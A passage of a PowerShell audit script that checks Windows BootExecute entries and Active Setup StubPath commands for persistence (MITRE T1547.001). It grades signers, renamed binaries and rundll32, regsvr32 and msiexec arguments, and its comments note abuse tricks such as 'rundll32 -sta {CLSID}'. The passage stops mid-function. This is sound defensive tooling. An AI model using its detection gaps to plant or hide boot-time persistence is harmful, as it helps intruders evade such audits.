# switches (/k:C, /q, /v, /m, /p ...), `*` and \??\<volume> arguments, with or
# without the `autocheck` keyword, separated by spaces or tabs and nothing
# else. Anything else -- another program, or an argument of another shape --
# is raised.
function Test-AutochkEntry {
    param([string]$Entry)
    return ((Get-AsciiFold ([string]$Entry)) -cmatch '^[ \t]*(autocheck[ \t]+)?autochk(\.exe)?([ \t]+(\*|/[a-z]+(:[a-z0-9]{1,8})?|\\\?\?\\([a-z]:|volume\{[0-9a-f-]+\})\\?))*[ \t]*\z')
}

# PURE. The native image a BootExecute entry runs. Session Manager takes the
# first word after its optional keywords (autocheck, async, debug) and looks
# for it in System32, adding .exe; a \??\X: path or a drive path names the
# file itself. Any other native path, and a network path, is returned as it
# is: named, never opened. The path is normalised, so a name that climbs out
# of System32 is not "in" it.
function Get-NativeImagePath {
    param([string]$Entry, [string]$SystemRoot = $env:SystemRoot)
    $e0 = ([string]$Entry).Trim(' ', "`t")
    # Keywords are found in the folded text and cut from the text as written
    # (folding A-Z keeps every position).
    $k = [regex]::Match((Get-AsciiFold $e0), '^(?:(?:autocheck|async|debug)(?:[ \t]+|\z))+')
    $e = $e0.Substring($k.Length)
    $tok = @($e -csplit '[ \t]+')[0]
    # A quoted image is read whole. If Session Manager does not honour the
    # quotes nothing runs; if it does, this is the file.
    if ($e.Length -gt 0 -and $e[0] -ceq [char]34) {
        $q = Get-IndexOf $e '"' 1
        if ($q -gt 1) { $tok = $e.Substring(1, $q - 1).Trim(' ', "`t") } else { $tok = $tok.Trim('"') }
    }
    if ($tok.Length -eq 0) { return '' }
    $tf = Get-AsciiFold $tok
    if ($tf -cmatch '^\\\?\?\\unc\\') { return ('\\' + $tok.Substring(8)) }
    if ($tf -cmatch '^\\\?\?\\[a-z]:[\\/]') { $tok = $tok.Substring(4) }
    elseif ($tf -cmatch '^\\systemroot\\') { $tok = $SystemRoot.TrimEnd('\') + $tok.Substring(11) }
    elseif ($tok -cmatch '^[\\/]') { return $tok }
    elseif ($tok -cnotmatch '^[A-Za-z]:[\\/]') { $tok = Join-WinPath (Join-WinPath $SystemRoot 'System32') $tok }
    $tok = $tok.Replace('/', '\')
    if (-not (Get-WinLeaf $tok).Contains('.')) { $tok = $tok + '.exe' }
    return (Get-NormalWinPath $tok)
}

# PURE. One BootExecute-family entry. $Facts is Get-FileFacts' answer for the
# image -- for the stock entry, for autochk.exe itself. Only the stock
# autochk entry, run by Microsoft's own autochk.exe, is OK.
function Get-BootEntryVerdict {
    param([string]$Value, [string]$Entry, [string]$Image, $Facts, [string]$SystemRoot = $env:SystemRoot)
    $e = Get-CleanText $Entry
    $img = Get-CleanText $Image
    $st = [string]$Facts.State
    $tech = '(T1547.001)'
    if (Test-AutochkEntry $Entry) {
        if ($st -eq 'signed' -and (Test-MicrosoftSigner ([string]$Facts.CN))) {
            # Microsoft's own file -- but is it autochk? Another of its native
            # tools copied over autochk.exe would run under the stock entry.
            # (A file that carries no built-in name is accepted: what
            # autochk.exe reports is RECALLED, not measured.)
            $built = Get-BuiltName $Facts
            if ($built.Length -gt 0 -and -not (Test-Same $built 'autochk.exe')) { return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry '$e' is the stock disk-check entry, but the program it runs before Windows starts ($img) was built as '$(Get-CleanText $built)', not as autochk.exe -- another Microsoft tool under the disk check's name. It runs at the NEXT START of Windows: do not restart before you have read this $tech." } }
            return @{ Sev = 'OK'; Line = "[OK] ${Value}: $e (Windows' boot-time disk check, the stock entry)" }
        }
        if ($st -eq 'signed') { return @{ Sev = 'CRITICAL'; Line = "[CRITICAL] $Value entry '$e' is the stock disk-check entry, but the program it runs before Windows starts ($img) is signed by $(Get-CleanText ([string]$Facts.CN)), not by Microsoft $tech." } }
        if ($st -eq 'unsigned') { return @{ Sev = 'CRITICAL'; Line = "[CRITICAL] $Value entry '$e' is the stock disk-check entry, but the program it runs before Windows starts ($img) is not validly signed ($($Facts.Status)) $tech." } }
        if ($st -eq 'absent' -or $st -eq 'dir') { return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry '$e' is the stock disk-check entry, but $img is not on disk -- Windows' own disk check is missing $tech." } }
        return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry '$e' is the stock disk-check entry, but the program it runs ($img) could not be verified ($(Get-CleanText ([string]$Facts.Why))) -- not graded $tech." }
    }
    if (([string]$Entry).Length -gt $script:MaxBootEntryLength) { return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry is $(([string]$Entry).Length) characters long -- not parsed; no boot program needs that. It begins: $($e.Substring(0, [Math]::Min(120, $e.Length))) $tech." } }
    if (([string]$Image).Length -eq 0) { return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry '$e' names no program this check could read -- read it by hand; Session Manager runs what this value holds before Windows starts $tech." } }
    $run = "$Value entry '$e' runs $img before Windows starts, as SYSTEM"
    if (Test-StagingText $Image) { return @{ Sev = 'CRITICAL'; Line = "[CRITICAL] $run, from a staging path $tech." } }
    if ($st -eq 'notlocal' -or $st -eq 'reparse') { return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry '$e' names $img, which is not a plain file on a local fixed drive -- not opened by this audit. Session Manager would run it before Windows starts $tech." } }
    if ($st -eq 'absent' -or $st -eq 'dir') { return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry '$e' names $img, which is not on disk -- Windows skips it at boot. A leftover of uninstalled software, or an implant whose file was removed or is yet to be dropped $tech." } }
    if ($st -eq 'unread') { return @{ Sev = 'WARNING'; Line = "[WARNING] $Value entry '$e' names $img, whose file could not be read ($(Get-CleanText ([string]$Facts.Why))) -- not graded $tech." } }
    if ($st -eq 'unverified') { return @{ Sev = 'WARNING'; Line = "[WARNING] $run, and its signature could not be verified ($(Get-CleanText ([string]$Facts.Why))) $tech." } }
    if ($st -ne 'signed') { return @{ Sev = 'CRITICAL'; Line = "[CRITICAL] $run, and it is not validly signed ($($Facts.Status)) $tech." } }
    $real = [string]$Facts.RealPath
    if ($real.Length -eq 0) { $real = $Image }
    if (Test-StagingText $real) { return @{ Sev = 'CRITICAL'; Line = "[CRITICAL] $run, from a staging path ($(Get-CleanText $real)) $tech." } }
    $cn = Get-CleanText ([string]$Facts.CN)
    if (Test-MicrosoftSigner ([string]$Facts.CN)) {
        $inSys = Test-InSystemDir $real $SystemRoot
        # The one Microsoft entry with a known cause, by its exact form
        # (RECALLED from servicing troubleshooting, not measured).
        $servicing = (Get-AsciiFold (Join-WinPath (Join-WinPath $SystemRoot 'System32') 'poqexec.exe')) + ' /display_progress \systemroot\winsxs\pending.xml'
        if ((Test-Same $Value 'SetupExecute') -and (Test-Same (Get-AsciiFold ([string]$Entry).Trim(' ', "`t")) $servicing)) {
            return @{ Sev = 'WARNING'; Line = "[WARNING] $run -- signed by $cn. This is the entry Windows servicing leaves while an update waits for a restart. If Windows Update says a restart is pending, that restart finishes the update and removes the entry. If no update is pending, find out what put it there before you restart $tech." }
        }
        $where = ''
        if (-not $inSys) { $where = ' It does not sit in System32, where Windows keeps its own boot programs.' }
        return @{ Sev = 'WARNING'; Line = "[WARNING] $run -- signed by $cn, but it is not the disk check.$where It runs at the NEXT START of Windows: do not restart before you have read the whole entry. A native tool does what it is told (autofmt formats a volume) $tech." }
    }
    return @{ Sev = 'WARNING'; Line = "[WARNING] $run -- signed by $cn. Antivirus boot-time scanners register here; anything else is persistence. It runs at the next start of Windows $tech." }
}

# PURE. The BootExecute family as a whole. $Reads maps each value name to a
# Read-RegValueState answer; $Probe and $DriveKind are Get-FileFacts'.
function Get-BootReport {
    param([hashtable]$Reads, [scriptblock]$Probe, [scriptblock]$DriveKind, [string]$KeyLabel, [string]$SystemRoot = $env:SystemRoot)
    $lines = New-Object System.Collections.Generic.List[string]
    $sev = 'OK'; $gap = 'OK'; $hits = New-Object System.Collections.Generic.List[string]
    $n = 0
    $autochk = Join-WinPath (Join-WinPath $SystemRoot 'System32') 'autochk.exe'
    foreach ($v in $script:BootValues) {
        $r = $Reads[$v]
        if ($null -eq $r) { continue }
        if ($r.State -eq 'nokey') {
            if (Test-Same $v 'BootExecute') { $lines.Add("[WARNING] BootExecute check NOT performed -- the Session Manager key ($KeyLabel) is not there. Every Windows has it, so the read did not reach the real key; a program run before Windows starts would go unseen (T1547.001)."); $gap = 'WARNING' }
            continue
        }
        if ($r.State -eq 'unreadable') {
            $lines.Add("[WARNING] $v check NOT performed -- $KeyLabel could not be read ($($r.Error)), so a program run before Windows starts would go unseen (T1547.001).")
            $gap = 'WARNING'; continue
        }
        if ($r.State -eq 'absent') {
            if (Test-Same $v 'BootExecute') { $lines.Add("[INFO] BootExecute value absent -- Windows normally holds 'autocheck autochk *' there, so the boot-time disk check is not registered. Nothing runs from it.") }
            continue
        }
        # A fault inside this check must never read as a clean value: it is
        # named on the value it happened on.
        try {
            # Windows writes these values as text (REG_MULTI_SZ). Any other kind
            # is not a form Windows writes, and is not read as a list of bytes.
            $kind = [string]$r.Kind
            if ($kind.Length -gt 0 -and -not (Test-InList $kind @('MultiString', 'String', 'ExpandString'))) {
                $lines.Add("[WARNING] $v entry is not text: the value is stored as $kind, which Windows never writes there -- not graded as a program; read it by hand (T1547.001).")
                $sev = Get-MaxSev $sev 'WARNING'; continue
            }
            $entries = @($r.Value | ForEach-Object { [string]$_ } | Where-Object { $_.Trim(' ', "`t").Length -gt 0 })
            if ($entries.Count -gt $script:MaxBootEntries) {
                $lines.Add("[WARNING] $v entry list holds $($entries.Count) entries; only the first $($script:MaxBootEntries) were graded -- Windows keeps one there (T1547.001).")
                $sev = Get-MaxSev $sev 'WARNING'
                $entries = @($entries | Select-Object -First $script:MaxBootEntries)
            }
            foreach ($e in $entries) {
                $n++
                $img = ''
                # Not looked up is 'unread', never 'signed'.
                $facts = @{ State = 'unread'; Why = 'not looked up' }
                if (Test-AutochkEntry $e) { $img = $autochk; $facts = Get-FileFacts $img $Probe $DriveKind }
                elseif ($e.Length -le $script:MaxBootEntryLength) {
                    $img = Get-NativeImagePath -Entry $e -SystemRoot $SystemRoot
                    if ($img.Length -gt 0 -and -not (Test-StagingText $img)) { $facts = Get-FileFacts $img $Probe $DriveKind }
                }
                $x = Get-BootEntryVerdict -Value $v -Entry $e -Image $img -Facts $facts -SystemRoot $SystemRoot
                $lines.Add($x.Line)
                if ($x.Sev -ne 'OK') {
                    $sev = Get-MaxSev $sev $x.Sev
                    if ($img.Length -gt 0 -and (Test-InList ([string]$facts.State) @('signed', 'unsigned', 'unverified')) -and -not (Test-StagingText $img)) { $hits.Add([string]$facts.RealPath) }
                }
            }
        } catch {
            $lines.Add("[WARNING] $v entry list could not be graded -- this check failed on it ($(Get-CleanText (Get-OneLine ([string]$_.Exception.Message)))); read the value by hand (T1547.001).")
            $sev = Get-MaxSev $sev 'WARNING'
        }
    }
    $cp = Get-CodePointNote @($lines.ToArray())
    if ($cp.Length -gt 0) { $lines.Add($cp) }
    if ($sev -eq 'OK' -and $gap -eq 'OK' -and $n -gt 0) { $lines.Add("[OK] BootExecute and its sibling values hold only Windows' own entries ($n graded).") }
    return @{ Lines = @($lines.ToArray()); Sev = $sev; Gap = $gap; Hits = @($hits.ToArray()) }
}

# PURE. A StubPath with its %variables% filled in, the way a 64-bit Windows
# would. A 32-bit PowerShell on a 64-bit Windows is handed the x86 folders
# for %ProgramFiles% and %CommonProgramFiles%; the 64-bit ones are in
# %ProgramW6432% and %CommonProgramW6432%, so those are used instead.
function Expand-StubText {
    param([string]$Raw)
    $t = [string]$Raw
    if ($script:wow64) {
        foreach ($pair in @(@('%programfiles%', '%ProgramW6432%'), @('%commonprogramfiles%', '%CommonProgramW6432%'))) {
            for ($n = 0; $n -lt 16; $n++) {
                $i = Get-IndexOf (Get-AsciiFold $t) ([string]$pair[0])
                if ($i -lt 0) { break }
                $t = $t.Substring(0, $i) + [string]$pair[1] + $t.Substring($i + ([string]$pair[0]).Length)
            }
        }
    }
    try { $t = [Environment]::ExpandEnvironmentVariables($t) } catch {}
    return $t
}

# PURE. The path one CreateProcess try names: a forward slash is a separator
# to Windows, and .exe is added when the last name has no extension (a name
# that ends in a period has one, an empty one).
function Get-TryPath {
    param([string]$Prefix)
    $t = ([string]$Prefix).Replace('/', '\')
    if (-not (Get-WinLeaf $t).Contains('.')) { $t = $t + '.exe' }
    return $t
}

# PURE. A normalised path with the trailing spaces of its FOLDER names
# removed. Windows keeps such a space when it looks a folder up (Microsoft,
# "File path formats on Windows systems": only the end of a path is trimmed),
# so "<name> /switch" read as a path names a folder "<name> ". Should any
# layer drop the space after all, the folder is "<name>": both readings are
# tried, and "nothing runs" is said only when neither is there.
function Get-SpaceTrimmedPath {
    param([string]$Path)
    $p = [string]$Path
    if ($p -cnotmatch '^[A-Za-z]:\\') { return $p }
    $segs = @($p.Substring(3) -csplit '\\')
    $keep = New-Object System.Collections.Generic.List[string]
    for ($i = 0; $i -lt $segs.Count; $i++) {
        $seg = [string]$segs[$i]
        if ($i -lt $segs.Count - 1) { $seg = $seg.TrimEnd(' ') }
        if ($seg.Length -gt 0) { $keep.Add($seg) }
    }
    return ($p.Substring(0, 2) + '\' + ($keep.ToArray() -join '\'))
}

# PURE (the disk only through Get-FileFacts and Find-OnSearchPath). The
# program a command line runs, found the way CreateProcess finds it: every
# whitespace-separated prefix in turn, the first that exists. Returns @{
#   Shape  found | notfound | notlocal | relative | none
#   Program, Facts, Rest (what follows the program)
#   At     which reading was found (0 = the first word, or the quoted name)
#   Quoted the program was written in quotes
#   Bare   the first word has no folder
#   Twin   for a name without a folder: the same name in the OTHER of the
#          Windows folder and System32 (which one runs depends on what starts
#          the command)
#   Tried  every place looked and found absent, in order
#   Named  the place a reader would call "the program" (for the message)
#   Unsure a reading of the line that this check may not open, or a file by
#          the name as written (no .exe added): "nothing runs" cannot be said
#   Truncated  the line has more words than are tried
#   First  the first try, as text
#   Full   the program was written with its drive, folders and extension }
# HOW WINDOWS STARTS A STUBPATH IS NOT MEASURED. These are CreateProcess's
# rules. Should it go through the shell instead, other files could answer to
# the same line (a .com or .bat beside the .exe, an App Paths entry); the
# header and THREAT_MODEL say so, and [OK] is given only to a line whose
# program is written with its full path and found at its first reading.
function Resolve-StubProgram {
    param([string]$Line, [scriptblock]$Probe, [scriptblock]$DriveKind, [scriptblock]$Which, [string]$SystemRoot, [string]$SystemDrive)
    $out = @{ Shape = 'none'; Program = ''; Facts = $null; Rest = ''; At = -1; Quoted = $false; Bare = $false; Twin = ''
              Tried = @(); Named = ''; Unsure = ''; UnsureIsFile = $false; Truncated = $false; First = ''; Full = $false }
    $l = ([string]$Line).Trim(' ', "`t")
    if ($l.Length -eq 0) { return $out }
    $cands = New-Object System.Collections.Generic.List[object]
    if ($l[0] -ceq [char]34) {
        $end = Get-IndexOf $l '"' 1
        if ($end -lt 2) { return $out }
        $q = $l.Substring(1, $end - 1)
        if ($q.Trim(' ', "`t").Length -eq 0) { return $out }
        $cands.Add(@{ Pre = $q; Rest = $l.Substring($end + 1); ArgLike = $false })
        $out.Quoted = $true
    } else {
        $tries = @(Get-CreateProcessTries $l)
        if ($tries.Count -ge $script:MaxTries) { $out.Truncated = $true }
        foreach ($t in $tries) {
            $try = [string]$t.Try
            $pre = $try
            if (-not (Test-Starts $l $try)) { $pre = $try.Substring(0, [Math]::Max(0, $try.Length - 4)) }
            $cands.Add(@{ Pre = $pre; Rest = $l.Substring([Math]::Min($pre.Length, $l.Length)); ArgLike = [bool]$t.ArgLike })
        }
    }
    if ($cands.Count -eq 0) { return $out }
    $out.First = Get-TryPath ([string]$cands[0].Pre)
    $out.Bare = (-not $out.First.Contains('\'))
    $out.Shape = 'notfound'
    $tried = New-Object System.Collections.Generic.List[string]
    $named = ''; $lastPlain = ''; $sawArg = $false
    $sys32 = Join-WinPath $SystemRoot 'System32'
    for ($i = 0; $i -lt $cands.Count; $i++) {
        $c = $cands[$i]
        $asIs = ([string]$c.Pre).Replace('/', '\')
        $written = $asIs
        $text = Get-TryPath ([string]$c.Pre)
        if ($c.ArgLike) { $sawArg = $true }
        $path = ''
        if ($text -cmatch '^\\\\') {
            if ($i -eq 0) { $out.Shape = 'notlocal'; $out.Program = $text }
            break
        }
        if ($text -cmatch '^[A-Za-z]:\\') { $path = $text }
        elseif ($text -cmatch '^\\') { $path = $SystemDrive.TrimEnd('\') + $text; $asIs = $SystemDrive.TrimEnd('\') + $asIs }
        elseif ($text.Contains('\')) {
            # A relative path with a folder lands wherever Windows starts the
            # command; this check cannot place it.
            if ($i -eq 0) { $out.Shape = 'relative'; $out.Program = $text }
            break
        } else {
            if (-not (Test-PlainName $text)) {
                if ($i -eq 0) { $out.Shape = 'notlocal'; $out.Program = $text }
                break
            }
            $w = Find-OnSearchPath $text $Which
            if ($w.Length -eq 0) { [void]$tried.Add($text); continue }
            $path = $w
            $asIs = ''
            # The same name in the Windows folder AND in System32: the folder
            # of the program that starts the command is searched first, and
            # this check does not know which program that is.
            $wf = Get-AsciiFold (Get-NormalWinPath $w)
            foreach ($other in @((Join-WinPath $sys32 $text), (Join-WinPath $SystemRoot $text))) {
                if (Test-Same (Get-AsciiFold $other) $wf) { continue }
                if ((Test-Same $wf (Get-AsciiFold (Join-WinPath $sys32 $text))) -or (Test-Same $wf (Get-AsciiFold (Join-WinPath $SystemRoot $text)))) {
                    $fo = Get-FileFacts $other $Probe $DriveKind
                    if (Test-Present $fo) { $out.Twin = [string]$fo.RealPath }
                }
            }
        }
        $f = Get-FileFacts $path $Probe $DriveKind
        $real = [string]$f.RealPath
        if ($f.State -eq 'absent' -or $f.State -eq 'dir') {
            # The same reading without a folder name's trailing space.
            $alt = Get-SpaceTrimmedPath $real
            if (-not (Test-Same $alt $real)) {
                $fa = Get-FileFacts $alt $Probe $DriveKind
                if ($fa.State -eq 'absent' -or $fa.State -eq 'dir') { [void]$tried.Add([string]$fa.RealPath) }
                else { $f = $fa; $real = [string]$fa.RealPath }
            }
        }
        if ($f.State -eq 'reparse') {
            $out.Shape = 'notlocal'; $out.Program = $real; $out.Facts = $f
            break
        }
        if ($f.State -eq 'notlocal') {
            if ($i -eq 0) { $out.Shape = 'notlocal'; $out.Program = $real; $out.Facts = $f; break }
            # A longer reading of the line. One no file can have is not a
            # program; one that could exist but may not be opened (a stream,
            # a device) is a place Windows might still run something from.
            if (Test-ImpossibleName $real) { break }
            if ($out.Unsure.Length -eq 0) { $out.Unsure = $real }
            continue
        }
        if ($f.State -eq 'absent' -or $f.State -eq 'dir') {
            [void]$tried.Add($real)
            if (-not $sawArg) {
                $lastPlain = $real
                if ($named.Length -eq 0 -and (Get-WinLeaf $asIs).Contains('.')) { $named = $real }
            }
            # ".exe" was added to a name written without one. A FILE by the
            # name as written is not what CreateProcess runs, but if Windows
            # starts the command another way it might be: with one there,
            # "nothing runs" is not said.
            if ($asIs.Length -gt 0 -and -not (Test-Same (Get-AsciiFold $asIs) (Get-AsciiFold $text))) {
                $fb = Get-FileFacts $asIs $Probe $DriveKind
                if ((Test-Present $fb) -and $out.Unsure.Length -eq 0) { $out.Unsure = [string]$fb.RealPath; $out.UnsureIsFile = $true }
            }
            continue
        }
        $out.Shape = 'found'; $out.Program = $real; $out.Facts = $f; $out.Rest = [string]$c.Rest; $out.At = $i
        # Written with its drive, its folders and its extension.
        $out.Full = (($written -cmatch '^[A-Za-z]:\\') -and (Test-Same $written $text))
        break
    }
    $out.Tried = @($tried.ToArray())
    if ($named.Length -eq 0) { $named = $lastPlain }
    if ($named.Length -eq 0 -and $tried.Count) { $named = $tried[$tried.Count - 1] }
    if ($named.Length -eq 0) { $named = $out.First }
    $out.Named = $named
    return $out
}

# PURE. What a program is, for this check.
#   Kind     scripthost | interpreter | vendor            (any signer)
#            stock-inert | stock-rundll | stock-regsvr | stock-msi | ms-other
#   Renamed  a Microsoft file whose own version resource names another
#            program: a host (cmd.exe as helper.exe) anywhere, or any other
#            name on a file at one of the known places.
#   Sure     the file IS the program its place and name say: signed by its
#            maker and built under that name. [OK] needs it.
# MEASURED on the runner 2026-11-28: the System32 programs are built under
# their own names; Edge's installer as 'setup.exe'; Chrome's chrmstp.exe
# carries no built-in name at all. Windows Mail is RECALLED.
function Get-ProgramClass {
    param([string]$Path, $Facts, [string]$SystemRoot)
    $pf = Get-AsciiFold ([string]$Path)
    $leaf = Get-WinLeaf $pf
    $orig = Get-BuiltName $Facts
    $ms = Test-MicrosoftSigner ([string]$Facts.CN)
    $out = @{ Leaf = $leaf; Original = $orig; Renamed = $false; Sure = $false; Kind = 'vendor' }
    $inSys = Test-InSystemDir $Path $SystemRoot
    $drive = (Get-AsciiFold $SystemRoot).Substring(0, 2)
    # What follows "<drive>\program files\" or "...\program files (x86)\".
    $under = ''
    foreach ($p in @('\program files\', '\program files (x86)\')) {
        if (Test-Starts $pf ($drive + $p)) { $under = $pf.Substring(($drive + $p).Length) }
    }
    $isEdge = ($under -cmatch '^microsoft\\edge(?: beta| dev)?\\application\\[0-9.]+\\installer\\setup\.exe\z')
    $isMail = (Test-Same $under 'windows mail\winmail.exe')
    $isChrome = ($under -cmatch '^google\\chrome\\application\\[0-9.]+\\installer\\chrmstp\.exe\z')
    $nameOk = ($orig.Length -gt 0 -and (Test-Same $orig $leaf))
    if ($ms -and $orig.Length -gt 0 -and -not (Test-Same $orig $leaf) -and ($inSys -or $isEdge -or $isMail -or (Test-InList $orig $script:HostLeaves))) {
        $out.Renamed = $true
    }
    if ((Test-InList $leaf $script:ScriptHostNames) -or (Test-InList $orig $script:ScriptHostNames)) { $out.Kind = 'scripthost'; $out.Sure = ($ms -and $nameOk -and $inSys); return $out }
    if (-not $ms) {
        if (($leaf -cmatch $script:InterpreterRx) -or ($orig -cmatch $script:InterpreterRx)) { $out.Kind = 'interpreter'; return $out }
        if ($isChrome -and (Test-Same ([string]$Facts.CN) 'Google LLC')) {
            if (Test-InList $orig @('', 'chrmstp.exe', 'setup.exe')) { $out.Kind = 'stock-inert'; $out.Sure = $true }
            # Google's signature on another Google program, put where
            # Chrome's installer belongs.
            else { $out.Renamed = $true }
        }
        return $out
    }
    $out.Kind = 'ms-other'
    if ($inSys) {
        if ((Test-Same $leaf 'ie4uinit.exe') -or (Test-Same $leaf 'unregmp2.exe')) { $out.Kind = 'stock-inert' }
        elseif (Test-Same $leaf 'rundll32.exe') { $out.Kind = 'stock-rundll' }
        elseif (Test-Same $leaf 'regsvr32.exe') { $out.Kind = 'stock-regsvr' }
        elseif (Test-Same $leaf 'msiexec.exe') { $out.Kind = 'stock-msi' }
        $out.Sure = $nameOk
        return $out
    }
    if ($isEdge -or $isMail) { $out.Kind = 'stock-inert'; $out.Sure = $nameOk }
    return $out
}

# PURE. The arguments of a command line, split the way Windows splits them
# (spaces and tabs outside double quotes). Not Ok when a quote is left open
# or there are more than any setup command carries.
function Get-ArgTokens {
    param([string]$Rest)
    $r = [string]$Rest
    $out = @{ Ok = $true; Why = ''; Tokens = @() }
    if ((($r.Length - $r.Replace('"', '').Length) % 2) -ne 0) { $out.Ok = $false; $out.Why = 'a quote that is never closed'; return $out }
    $list = New-Object System.Collections.Generic.List[object]
    foreach ($m in [regex]::Matches($r, '(?:[^ \t"]+|"[^"]*")+')) {
        $list.Add(@{ Text = $m.Value.Replace('"', ''); Quoted = $m.Value.Contains('"'); Index = $m.Index })
        if ($list.Count -gt $script:MaxArgTokens) { $out.Ok = $false; $out.Why = "more than $($script:MaxArgTokens) arguments"; return $out }
    }
    $out.Tokens = @($list.ToArray())
    return $out
}

# PURE. The first argument that is not a plain switch, a switch with a plain
# value, or a plain word -- or '' when all are. This is all the check can
# say about arguments whose program it does not know: it cannot tell what a
# path, a number, an address or a quoted string will be used for.
function Get-UnaccountedArg {
    param([string]$Rest)
    $t = Get-ArgTokens $Rest
    if (-not $t.Ok) { return [string]$t.Why }
    foreach ($k in @($t.Tokens)) {
        $x = [string]$k.Text
        if ($k.Quoted -or -not (($x -cmatch $script:RxSwitch) -or ($x -cmatch $script:RxWord))) {
            if ($x.Length -eq 0) { return '""' }
            return $x
        }
    }
    return ''
}

# PURE. For a program this check does not know: the first argument that is
# not a plain switch, a switch with a plain value ("--channel=stable"), or a
# plain word directly after a bare switch ("--enc utf8", read as its value)
# -- or '' when all are. A word on its own is where a tool takes what to do
# or where to connect ("tunnel run <name>", a host), so it is not accounted
# for.
function Get-UnaccountedVendorArg {
    param([string]$Rest)
    $t = Get-ArgTokens $Rest
    if (-not $t.Ok) { return [string]$t.Why }
    $afterBare = $false
    foreach ($k in @($t.Tokens)) {
        $x = [string]$k.Text
        if (-not $k.Quoted -and $x -cmatch $script:RxSwitch) { $afterBare = ($x -cmatch $script:RxPlainSwitch); continue }
        if (-not $k.Quoted -and $afterBare -and $x -cmatch $script:RxWord) { $afterBare = $false; continue }
        if ($x.Length -eq 0) { return '""' }
        return $x
    }
    return ''
}

# PURE. "<dll>,<entry point>" as rundll32 reads it (Microsoft, "RunOnce
# Registry Key": Rundll32[.exe] DllName,EntryPoint[Arguments] -- no other
# comma in DllName, default extension .dll, a space before the arguments).
# The DLL is a quoted string, or runs to the first comma and holds no space;
# the entry point is a name. Tail is whatever follows: text handed to the
# entry point, and the entry points that take something (LaunchApplication,
# RegisterOCX, Control_RunDLL <cpl> ...) run it.
function Get-DllSpec {
    param([string]$Spec)
    $s = ([string]$Spec).Trim(' ', "`t")
    $out = @{ Ok = $false; Dll = ''; Export = ''; Tail = '' }
    $m = [regex]::Match($s, '^"([^"]+)"[ \t]*,[ \t]*([^ \t,]+)[ \t]*(.*)\z')
    if (-not $m.Success) { $m = [regex]::Match($s, '^([^ \t,"]+),[ \t]*([^ \t,]+)[ \t]*(.*)\z') }
    if (-not $m.Success) { return $out }
    if ($m.Groups[2].Value -cnotmatch $script:RxExport) { return $out }
    $out.Ok = $true
    $out.Dll = $m.Groups[1].Value.Trim(' ', "`t")
    $out.Export = $m.Groups[2].Value
    $out.Tail = $m.Groups[3].Value.Trim(' ', "`t")
    return $out
}

# PURE. Can every argument of a known setup program be accounted for?
# Returns @{ Ok; Why (the text that could not be); Files = @( @{ Text; Dll;
# Must } ) still to be verified; ByCode (msiexec named a product code); Log
# (a log file msiexec is told to write: a destination, not something it
# runs); Known (the line is one Windows, Edge or Chrome keeps -- still
# subject to the files verifying) }.
function Get-StockArgAccount {
    param([string]$Kind, [string]$Rest, [string]$Leaf = '')
    $out = @{ Ok = $true; Why = ''; Files = @(); ByCode = $false; Log = ''; Known = $false }
    $files = New-Object System.Collections.Generic.List[object]
    $t = Get-ArgTokens $Rest
    if (-not $t.Ok) { $out.Ok = $false; $out.Why = [string]$t.Why; return $out }
    $tokens = @($t.Tokens)
    if ($Kind -eq 'stock-inert') {
        $bad = Get-UnaccountedArg $Rest
        if ($bad.Length -gt 0) { $out.Ok = $false; $out.Why = $bad; return $out }
        $known = @(Get-KnownArgs $Leaf)
        $all = ($tokens.Count -gt 0)
        foreach ($k in $tokens) { if (-not (Test-InList (Get-AsciiFold ([string]$k.Text)) $known)) { $all = $false } }
        $out.Known = $all
        return $out
    }
    if ($Kind -eq 'stock-rundll') {
        # No switch before the DLL: `rundll32 -sta {CLSID}` runs whatever COM
        # object that class id names.
        $spec = ([string]$Rest).Trim(' ', "`t")
        $d = Get-DllSpec $spec
        if (-not $d.Ok) { $out.Ok = $false; $out.Why = $(if ($spec.Length -gt 0) { $spec } else { 'no DLL' }); return $out }
        $dllLeaf = Get-AsciiFold (Get-WinLeaf (([string]$d.Dll).Replace('/', '\')))
        if (-not $dllLeaf.Contains('.')) { $dllLeaf = $dllLeaf + '.dll' }
        $key = $dllLeaf + '|' + [string]$d.Export + '|' + ((@(([string]$d.Tail) -csplit '[ \t]+') | Where-Object { $_.Length -gt 0 }) -join ' ')
        $out.Known = (Test-InList $key $script:KnownDllCalls)
        # Text after an entry point is handed to it. Only a known line may
        # carry any.
        if (([string]$d.Tail).Length -gt 0 -and -not $out.Known) { $out.Ok = $false; $out.Why = [string]$d.Tail; return $out }
        $files.Add(@{ Text = [string]$d.Dll; Dll = $true; Must = (([string]$d.Tail).Length -gt 0) })
        $out.Files = @($files.ToArray())
        return $out
    }
    if ($Kind -eq 'stock-regsvr') {
        $sw = New-Object System.Collections.Generic.List[string]
        $valued = ''
        foreach ($k in $tokens) {
            $x = [string]$k.Text
            if (-not $k.Quoted -and $x -cmatch $script:RxPlainSwitch) { $sw.Add((Get-AsciiFold $x)); continue }
            # /i:<text> is handed to the DLL's own install routine.
            if (-not $k.Quoted -and $x -cmatch $script:RxSwitch) { $sw.Add((Get-AsciiFold $x)); if ($valued.Length -eq 0) { $valued = $x }; continue }
            if ($x -cmatch '^[-/]') { $out.Ok = $false; $out.Why = $x; return $out }
            $files.Add(@{ Text = $x; Dll = $true; Must = $false })
        }
        if ($files.Count -eq 0) { $out.Ok = $false; $out.Why = 'no DLL'; return $out }
        if ($files.Count -eq 1) {
            $dllLeaf = Get-AsciiFold (Get-WinLeaf (([string]$files[0].Text).Replace('/', '\')))
            if (-not $dllLeaf.Contains('.')) { $dllLeaf = $dllLeaf + '.dll' }
            # Sorted by character code, not by the machine's language rules.
            $swl = [string[]]@($sw.ToArray())
            [Array]::Sort($swl, [StringComparer]::Ordinal)
            $out.Known = (Test-InList ($dllLeaf + '|' + ($swl -join ' ')) $script:KnownRegsvr)
        }
        if ($valued.Length -gt 0 -and -not $out.Known) { $out.Ok = $false; $out.Why = $valued; return $out }
        if ($out.Known) { $files[0].Must = $true }
        $out.Files = @($files.ToArray())
        return $out
    }
    if ($Kind -eq 'stock-msi') {
        for ($i = 0; $i -lt $tokens.Count; $i++) {
            $k = $tokens[$i]
            $x = [string]$k.Text
            if (-not $k.Quoted -and (Get-AsciiFold $x) -cmatch $script:RxMsiLog) {
